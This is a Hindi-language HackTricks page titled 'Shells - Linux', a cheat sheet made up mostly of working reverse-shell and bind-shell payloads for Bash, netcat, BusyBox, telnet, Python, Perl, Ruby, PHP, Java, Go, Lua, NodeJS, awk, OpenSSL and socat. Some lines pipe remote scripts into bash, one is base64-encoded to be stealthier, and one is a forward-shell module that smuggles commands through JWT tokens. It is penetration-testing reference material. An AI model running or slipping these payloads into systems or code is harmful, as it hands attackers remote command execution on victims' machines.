# Shells - Linux

{{#include ../../banners/hacktricks-training.md}}

**इनमें से किसी भी shell के बारे में सवाल हों, तो आप उन्हें** [**https://explainshell.com/**](https://explainshell.com/) **पर जाँच सकते हैं।**<sup>[[9]](#references)</sup>

## Full TTY

**Reverse shell मिलने के बाद**[ **full TTY पाने के लिए यह पेज पढ़ें**](full-ttys.md)**।**

नीचे संकलित baseline reverse-shell payloads, HighOn.Coffee और PayloadsAllTheThings cheat sheets में भी दस्तावेज़ित हैं; इनमें से कोई payload चुनने से पहले target पर interpreter और utility की उपलब्धता जाँच लें।<sup>[[1]](#references)[[4]](#references)</sup>

## Bash | sh

```bash
curl https://reverse-shell.sh/1.1.1.1:3000 | bash
bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1
bash -i >& /dev/udp/127.0.0.1/4242 0>&1 #UDP
0<&196;exec 196<>/dev/tcp/<ATTACKER-IP>/<PORT>; sh <&196 >&196 2>&196
exec 5<>/dev/tcp/<ATTACKER-IP>/<PORT>; while read line 0<&5; do $line 2>&5 >&5; done

#Short and bypass (credits to Dikline)
(sh)0>/dev/tcp/10.10.10.10/9091
#after getting the previous shell to get the output to execute
exec >&0
```

अन्य shells—sh, ash, bsh, csh, ksh, zsh, pdksh, tcsh और bash—के साथ जाँचना न भूलें।

### प्रतीकों के लिए सुरक्षित shell

```bash
#If you need a more stable connection do:
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/<PORT> 0>&1'

#Stealthier method
#B64 encode the shell like: echo "bash -c 'bash -i >& /dev/tcp/10.8.4.185/4444 0>&1'" | base64 -w0
echo bm9odXAgYmFzaCAtYyAnYmFzaCAtaSA+JiAvZGV2L3RjcC8xMC44LjQuMTg1LzQ0NDQgMD4mMScK | base64 -d | bash 2>/dev/null
```

#### Shell की व्याख्या

निम्नलिखित बिंदु Bash के दस्तावेज़ीकृत interactive और redirection व्यवहार का सारांश देते हैं:<sup>[[10]](#references)[[11]](#references)</sup>

1. **`bash -i`**: कमांड का यह हिस्सा interactive (`-i`) Bash shell शुरू करता है।
2. **`>&`**: कमांड का यह हिस्सा **standard output** (`stdout`) और **standard error** (`stderr`), दोनों को **एक ही destination पर redirect करने** का संक्षिप्त notation है।
3. **`/dev/tcp/<ATTACKER-IP>/<PORT>`**: यह एक special file है, जो **निर्दिष्ट IP address और port से TCP connection दर्शाती है**।
   - **Output और error streams को इस file पर redirect करके**, यह कमांड प्रभावी रूप से interactive shell session का output attacker की machine पर भेजती है।
4. **`0>&1`**: कमांड का यह हिस्सा **standard input (`stdin`) को standard output (`stdout`) वाले destination पर redirect करता है**।

### File में बनाएँ और execute करें

```bash
echo -e '#!/bin/bash\nbash -i >& /dev/tcp/1<ATTACKER-IP>/<PORT> 0>&1' > /tmp/sh.sh; bash /tmp/sh.sh;
wget http://<IP attacker>/shell.sh -P /tmp; chmod +x /tmp/shell.sh; /tmp/shell.sh
```

## Forward Shell

जब RCE उपलब्ध हो, लेकिन firewall, NAT या outbound filtering के कारण reverse shell ब्लॉक हो, तो RCE channel पर forward shell एक semi-interactive session दे सकता है।<sup>[[12]](#references)</sup>

इस काम के लिए [toboggan](https://github.com/n3rada/toboggan.git) एक अनुशंसित tool है, जो command-execution primitive को interactive session में लपेटता है।<sup>[[12]](#references)</sup>

toboggan का उपयोग करने के लिए, अपने target system के RCE context के अनुसार Python module बनाएं; इसके module interface में `execute(command, timeout)` function होना चाहिए, जो command का output लौटाए।<sup>[[12]](#references)</sup> उदाहरण के लिए, `nix.py` नाम का module इस तरह बनाया जा सकता है:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

मॉड्यूल को toboggan के वर्तमान कमांड-लाइन फ़ॉर्म के साथ चलाएँ:<sup>[[12]](#references)</sup>

```shell
toboggan nix.py
```

इससे interactive session शुरू होता है। Built-in Burp Suite backend के लिए `toboggan --request burp_request.xml` का उपयोग करें; command-wrapper backend के लिए `toboggan --exec-wrapper '<command_template>'` का उपयोग करें।<sup>[[12]](#references)</sup>

एक अन्य विकल्प `IppSec` का forward-shell implementation है [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell)।<sup>[[13]](#references)</sup>

आपको निम्नलिखित हिस्सों में बदलाव करने होंगे:<sup>[[13]](#references)</sup>

- Vulnerable host का URL
- आपके payload का prefix और suffix (यदि कोई हो)
- Payload भेजने का तरीका (headers? data? अतिरिक्त जानकारी?)

इसके बाद, आप **commands भेज** सकते हैं या full PTY पाने के लिए **`upgrade` command** का उपयोग कर सकते हैं; implementation लगभग 1.3 सेकंड के अंतराल पर output को poll करता है।<sup>[[13]](#references)</sup>

## Netcat

```bash
nc -e /bin/sh <ATTACKER-IP> <PORT>
nc <ATTACKER-IP> <PORT> | /bin/sh #Blind
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ATTACKER-IP> <PORT> >/tmp/f
nc <ATTACKER-IP> <PORT1>| /bin/bash | nc <ATTACKER-IP> <PORT2>
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | nc <ATTACKER-IP> <PORT> 1>/tmp/bkpipe
```

## BusyBox

BusyBox कई utilities को एक छोटे executable में जोड़ता है और छोटे या embedded Linux systems में आम है। अगर standalone `nc` मौजूद न हो, तो देखें कि क्या BusyBox इसे उपलब्ध कराता है:<sup>[[8]](#references)[[19]](#references)</sup>

```bash
busybox --list-full | grep -E '(^|/)nc$'
busybox nc <ATTACKER-IP> <PORT> -e /bin/sh
busybox nc <ATTACKER-IP> <PORT> -e sh
```

यदि `busybox nc` मौजूद है, लेकिन interactive execution अस्थिर है, तो `nc` section के FIFO pattern को उस applet के अनुसार ढालें:<sup>[[2]](#references)[[8]](#references)</sup>

```bash
rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|busybox nc <ATTACKER-IP> <PORT> >/tmp/f
```

## gsocket

[https://www.gsocket.io/deploy/](https://www.gsocket.io/deploy/) पर आधिकारिक deployment निर्देश देखें।<sup>[[14]](#references)</sup>

```bash
bash -c "$(curl -fsSL gsocket.io/x)"
```

## Telnet

```bash
telnet <ATTACKER-IP> <PORT> | /bin/sh #Blind
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|telnet <ATTACKER-IP> <PORT> >/tmp/f
telnet <ATTACKER-IP> <PORT> | /bin/bash | telnet <ATTACKER-IP> <PORT>
rm -f /tmp/bkpipe;mknod /tmp/bkpipe p;/bin/sh 0</tmp/bkpipe | telnet <ATTACKER-IP> <PORT> 1>/tmp/bkpipe
```

## Whois

**आक्रमणकर्ता**

```bash
while true; do nc -l <port>; done
```

Whois section में वर्णित वही Enter/CTRL+D input sequence इस्तेमाल करें।<sup>[[3]](#references)</sup>

**पीड़ित**

```bash
export X=Connected; while true; do X=`eval $(whois -h <IP> -p <Port> "Output: $X")`; sleep 1; done
```

## Python

```bash
#Linux
export RHOST="127.0.0.1";export RPORT=12345;python -c 'import sys,socket,os,pty;s=socket.socket();s.connect((os.getenv("RHOST"),int(os.getenv("RPORT"))));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'
#IPv6
python -c 'import socket,subprocess,os,pty;s=socket.socket(socket.AF_INET6,socket.SOCK_STREAM);s.connect(("dead:beef:2::125c",4343,0,2));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=pty.spawn("/bin/sh");'
```

## Perl

```bash
perl -e 'use Socket;$i="<ATTACKER-IP>";$p=80;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"[IPADDR]:[PORT]");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

## Ruby

```bash
ruby -rsocket -e'f=TCPSocket.open("10.0.0.1",1234).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("[IPADDR]","[PORT]");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

## PHP

```php
// Using 'exec' is the most common method, but assumes that the file descriptor will be 3.
// Using this method may lead to instances where the connection reaches out to the listener and then closes.
php -r '$sock=fsockopen("10.0.0.1",1234);exec("/bin/sh -i <&3 >&3 2>&3");'

// Using 'proc_open' makes no assumptions about what the file descriptor will be.
// See https://security.stackexchange.com/a/198944 for more information
<?php $sock=fsockopen("10.0.0.1",1234);$proc=proc_open("/bin/sh -i",array(0=>$sock, 1=>$sock, 2=>$sock), $pipes); ?>

<?php exec("/bin/bash -c 'bash -i >/dev/tcp/10.10.14.8/4444 0>&1'"); ?>
```

## Java

```bash
r = Runtime.getRuntime()
p = r.exec(["/bin/bash","-c","exec 5<>/dev/tcp/ATTACKING-IP/80;cat <&5 | while read line; do \$line 2>&5 >&5; done"] as String[])
p.waitFor()
```

## Ncat

```bash
victim> ncat <ip> <port,eg.443> --ssl  -c  "bash -i 2>&1"
attacker> ncat -l <port,eg.443> --ssl
```

### एक explicit outbound proxy के माध्यम से

अगर target किसी HTTP `CONNECT` या SOCKS proxy तक पहुँच सकता है, लेकिन listener से सीधा TCP connection नहीं खोल सकता, तो connect mode में **Ncat** का इस्तेमाल करें। Proxy को listener के host और port तक tunnel की अनुमति देनी चाहिए; `CONNECT` केवल setup के बाद bytes forward करता है, इसलिए HTTP proxy का इस्तेमाल करने मात्र से plain shell, **HTTP traffic नहीं बन जाता और न ही encrypted होता है**।<sup>[[20]](#references)[[21]](#references)[[22]](#references)</sup>

```bash
# Attacker: expose a listener reachable from the proxy
ncat -l 443

# Target: HTTP CONNECT proxy (default proxy type)
ncat --proxy <PROXY_HOST>:<PROXY_PORT> --proxy-type http --exec "/bin/sh -i" <ATTACKER_HOST> 443

# Target: use this instead for a SOCKS5 proxy
ncat --proxy <PROXY_HOST>:<PROXY_PORT> --proxy-type socks5 --exec "/bin/sh -i" <ATTACKER_HOST> 443
```

प्रमाणीकृत प्रॉक्सी के लिए, Ncat `--proxy-auth` या `NCAT_PROXY_AUTH` स्वीकार करता है (बाद वाला विकल्प कमांड आर्ग्युमेंट्स में क्रेडेंशियल्स डालने से बचाता है)।<sup>[[23]](#references)</sup> डिफ़ॉल्ट रूप से प्रॉक्सी destination hostnames को resolve करता है; `--proxy-dns local` का उपयोग केवल तभी करें जब local resolution आवश्यक हो।<sup>[[23]](#references)</sup> यदि प्रॉक्सी `CONNECT` से आगे TLS या application protocols लागू करता है, तो यह मानने के बजाय कि port 443 एक raw shell को छिपा देता है, उपयुक्त encrypted transport का उपयोग करें; WebSocket-based transport के लिए [tunneling and port forwarding](../tunneling-and-port-forwarding.md) देखें।<sup>[[22]](#references)[[24]](#references)</sup>

## Golang

```bash
echo 'package main;import"os/exec";import"net";func main(){c,_:=net.Dial("tcp","192.168.0.134:8080");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go && rm /tmp/t.go
```

## Lua

```bash
#Linux
lua -e "require('socket');require('os');t=socket.tcp();t:connect('10.0.0.1','1234');os.execute('/bin/sh -i <&3 >&3 2>&3');"
#Windows & Linux
lua5.1 -e 'local host, port = "127.0.0.1", 4444 local socket = require("socket") local tcp = socket.tcp() local io = require("io") tcp:connect(host, port); while true do local cmd, status, partial = tcp:receive() local f = io.popen(cmd, 'r') local s = f:read("*a") f:close() tcp:send(s) if status == "closed" then break end end tcp:close()'
```

## NodeJS

```javascript
(function(){
    var net = require("net"),
        cp = require("child_process"),
        sh = cp.spawn("/bin/sh", []);
    var client = new net.Socket();
    client.connect(8080, "10.17.26.64", function(){
        client.pipe(sh.stdin);
        sh.stdout.pipe(client);
        sh.stderr.pipe(client);
    });
    return /a/; // Prevents the Node.js application form crashing
})();


or

require('child_process').exec('nc -e /bin/sh [IPADDR] [PORT]')
require('child_process').exec("bash -c 'bash -i >& /dev/tcp/10.10.14.2/6767 0>&1'")

or

-var x = global.process.mainModule.require
-x('child_process').exec('nc [IPADDR] [PORT] -e /bin/bash')

or

// If you get to the constructor of a function you can define and execute another function inside a string
"".sub.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()
"".__proto__.constructor.constructor("console.log(global.process.mainModule.constructor._load(\"child_process\").execSync(\"id\").toString())")()


or

// Abuse this syntax to get a reverse shell
var fs = this.process.binding('fs');
var fs = process.binding('fs');

or

https://gitlab.com/0x4ndr3/blog/blob/master/JSgen/JSgen.py
```

## Zsh (अंतर्निहित TCP)

```bash
# Requires no external binaries; leverages zsh/net/tcp module
zsh -c 'zmodload zsh/net/tcp; ztcp <ATTACKER-IP> <PORT>; zsh -i <&$REPLY >&$REPLY 2>&$REPLY'
```

## Rustcat (rcat)

[https://github.com/robiot/rustcat](https://github.com/robiot/rustcat) – Rust में लिखा आधुनिक netcat-जैसा listener।<sup>[[5]](#references)</sup>

```bash
# Attacker – interactive listener with history & tab-completion
rcat listen -ib 55600

# Victim – download a Linux release binary and connect back with /bin/bash
curl -L https://github.com/robiot/rustcat/releases/download/v3.0.0/rcat-v3.0.0-linux-x86_64 -o /tmp/rcat \
  && chmod +x /tmp/rcat \
  && /tmp/rcat connect -s /bin/bash <ATTACKER-IP> 55600
```

प्रोजेक्ट में दर्ज सुविधाओं में शामिल हैं:<sup>[[5]](#references)</sup>
- interactive mode में command history और tab completion
- `connect` द्वारा इस्तेमाल किए जाने वाले shell executable को चुनने के लिए `-s`

## pwncat-cs

अगर आपके पास पहले से **कोई भी raw reverse shell** है, लेकिन आप ऐसा listener चाहते हैं जो अधिक उपयोगी session सेट कर सके, तो `pwncat-cs` connection संभाल सकता है और remote PTY का प्रयास कर सकता है।<sup>[[7]](#references)</sup>

```bash
# Attacker - catch a plain reverse shell and auto-upgrade it when possible
python3 -m pip install --user pwncat-cs
pwncat-cs -lp 4444

# Victim - reuse any payload from this page
bash -c 'bash -i >& /dev/tcp/<ATTACKER-IP>/4444 0>&1'
```

यह **एन्क्रिप्टेड** `ssl-bind` और `ssl-connect` channels को भी सपोर्ट करता है, इसलिए transport encryption की ज़रूरत होने पर आप इसे `ncat --ssl` या `socat OPENSSL:` payloads के साथ इस्तेमाल कर सकते हैं।<sup>[[7]](#references)</sup>

## revsh (एन्क्रिप्टेड और pivoting के लिए तैयार)

`revsh` एक छोटा C client/server है, जो **एन्क्रिप्टेड Diffie-Hellman tunnel** पर पूरा TTY देता है और reverse VPN-जैसी pivoting के लिए वैकल्पिक रूप से **TUN/TAP** interface जोड़ सकता है।<sup>[[6]](#references)</sup>

```bash
# Build after preparing the OpenSSL dependency as described in the repository README
git clone https://github.com/emptymonkey/revsh && cd revsh && make

# Attacker – controller/listener on 443
revsh -c 0.0.0.0:443

# Victim – reverse shell over the encrypted tunnel
./revsh <ATTACKER-IP>:443
```

`revsh` में दस्तावेज़ किए गए उपयोगी flags में शामिल हैं:<sup>[[6]](#references)</sup>
- `-b`: bind-shell mode (इसे दोनों सिरों पर enable करें)
- `-D [LHOST:]LPORT` या `-B [RHOST:]RPORT`: dynamic SOCKS 4/4a/5 forwarding
- `-x`: proxies के automatic setup को disable करें, जिसमें default TUN/TAP setup भी शामिल है

Encrypted tunnel shell traffic को plaintext के रूप में expose होने से बचाता है, लेकिन अपने आप network policy को bypass नहीं करता।<sup>[[6]](#references)</sup>

## OpenSSL

यह section certificate बनाने और TLS पर shell ले जाने के लिए OpenSSL के `req`, `s_server` और `s_client` commands का उपयोग करता है।<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

हमलावर (Kali)

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes #Generate certificate
openssl s_server -quiet -key key.pem -cert cert.pem -port <l_port>
```

पीड़ित

```bash
#Linux - one-port TLS shell using a named pipe
mkfifo /tmp/.s; /bin/sh -i </tmp/.s 2>&1 | openssl s_client -quiet -connect <ATTACKER_IP>:<PORT> >/tmp/.s; rm /tmp/.s

#If the target needs SNI / hostname validation to blend with a fronted TLS service
mkfifo /tmp/.s; /bin/sh -i </tmp/.s 2>&1 | openssl s_client -quiet -servername <DOMAIN> -verify_return_error -verify_hostname <DOMAIN> -connect <ATTACKER_IP>:<PORT> >/tmp/.s; rm /tmp/.s
```

जब आपको अलग-अलग input/output channels चाहिए हों, तब भी आप क्लासिक **two-listener** pattern का उपयोग कर सकते हैं।<sup>[[16]](#references)[[17]](#references)</sup>

```bash
#Linux
openssl s_client -quiet -connect <ATTACKER_IP>:<PORT1>|/bin/bash|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>

#Windows
openssl.exe s_client -quiet -connect <ATTACKER_IP>:<PORT1>|cmd.exe|openssl s_client -quiet -connect <ATTACKER_IP>:<PORT2>
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

### Bind shell

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP:<victim_ip>:1337
```

### Reverse shell

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

## Awk

```bash
awk 'BEGIN {s = "/inet/tcp/0/<IP>/<PORT>"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null
```

## Finger

**आक्रमणकर्ता**

```bash
while true; do nc -l 79; done
```

कमांड भेजने के लिए उसे लिखें, Enter दबाएँ और CTRL+D दबाएँ (STDIN रोकने के लिए)।<sup>[[3]](#references)</sup>

**पीड़ित**

```bash
export X=Connected; while true; do X=`eval $(finger "$X"@<IP> 2> /dev/null')`; sleep 1; done

export X=Connected; while true; do X=`eval $(finger "$X"@<IP> 2> /dev/null | grep '!'|sed 's/^!//')`; sleep 1; done
```

## Gawk

```bash
#!/usr/bin/gawk -f

BEGIN {
        Port    =       8080
        Prompt  =       "bkd> "

        Service = "/inet/tcp/" Port "/0/0"
        while (1) {
                do {
                        printf Prompt |& Service
                        Service |& getline cmd
                        if (cmd) {
                                while ((cmd |& getline) > 0)
                                        print $0 |& Service
                                close(cmd)
                        }
                } while (cmd != "exit")
                close(Service)
        }
}
```

## Xterm

यह पोर्ट 6001 पर आपके सिस्टम से कनेक्ट करने की कोशिश करेगा।<sup>[[2]](#references)</sup>

```bash
xterm -display 10.0.0.1:1
```

Reverse shell को पकड़ने के लिए, नीचे दिखाए अनुसार port 6001 पर listening X server का उपयोग करें।<sup>[[2]](#references)</sup>

```bash
# Authorize host
xhost +targetip
# Listen
Xnest :1
```

## Groovy

[**frohoff**](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76) द्वारा। ध्यान दें: Java reverse shell, Groovy के लिए भी काम करता है।<sup>[[18]](#references)</sup>

```bash
String host="localhost";
int port=8044;
String cmd="cmd.exe";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Reverse Shell Cheat Sheet: PHP, ASP, Netcat, Bash और Python](https://highon.coffee/blog/reverse-shell-cheat-sheet/)
- [2] [Reverse Shell Cheat Sheet](https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet)
- [3] [Reverse Shells के लिए Whois और Finger का उपयोग](https://tcm1911.github.io/posts/whois-and-finger-reverse-shell/)
- [4] [PayloadsAllTheThings - Reverse Shell Cheatsheet](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Reverse%20Shell%20Cheatsheet.md)
- [5] [rustcat - आधुनिक port listener और reverse shell](https://github.com/robiot/rustcat)
- [6] [revsh - terminal support, data tunneling और उन्नत pivoting क्षमताओं वाला reverse shell](https://github.com/emptymonkey/revsh)
- [7] [pwncat (pwncat-cs) - post-exploitation platform](https://github.com/calebstewart/pwncat)
- [8] [busybox | GTFOBins](https://gtfobins.org/gtfobins/busybox/)
- [9] [explainshell.com](https://explainshell.com/)
- [10] [Bash Reference Manual: Redirections](https://www.gnu.org/s/bash/manual/html_node/Redirections.html)
- [11] [Bash Reference Manual: Bash को लागू करना](https://www.gnu.org/software/bash/manual/html_node/Invoking-Bash.html)
- [12] [toboggan](https://github.com/n3rada/toboggan)
- [13] [forward-shell](https://github.com/IppSec/forward-shell)
- [14] [Global Socket deployment निर्देश](https://www.gsocket.io/deploy/)
- [15] [openssl-req](https://docs.openssl.org/4.0/man1/openssl-req/)
- [16] [openssl-s_server](https://docs.openssl.org/master/man1/openssl-s_server/)
- [17] [openssl-s_client](https://docs.openssl.org/master/man1/openssl-s_client/)
- [18] [शुद्ध Groovy/Java Reverse Shell](https://gist.github.com/frohoff/fed1ffaab9b9beeb1c76)
- [19] [BusyBox](https://busybox.net/about.html)
- [20] [Ncat Proxying](https://nmap.org/ncat/guide/ncat-proxy.html)
- [21] [Ncat Command Execution](https://nmap.org/ncat/guide/ncat-exec.html)
- [22] [RFC 9110: CONNECT](https://www.rfc-editor.org/rfc/rfc9110.html#section-9.3.6)
- [23] [Ncat Reference Guide](https://nmap.org/book/ncat-man.html)
- [24] [wstunnel README](https://github.com/erebe/wstunnel/blob/main/README.md)

{{#include ../../banners/hacktricks-training.md}}
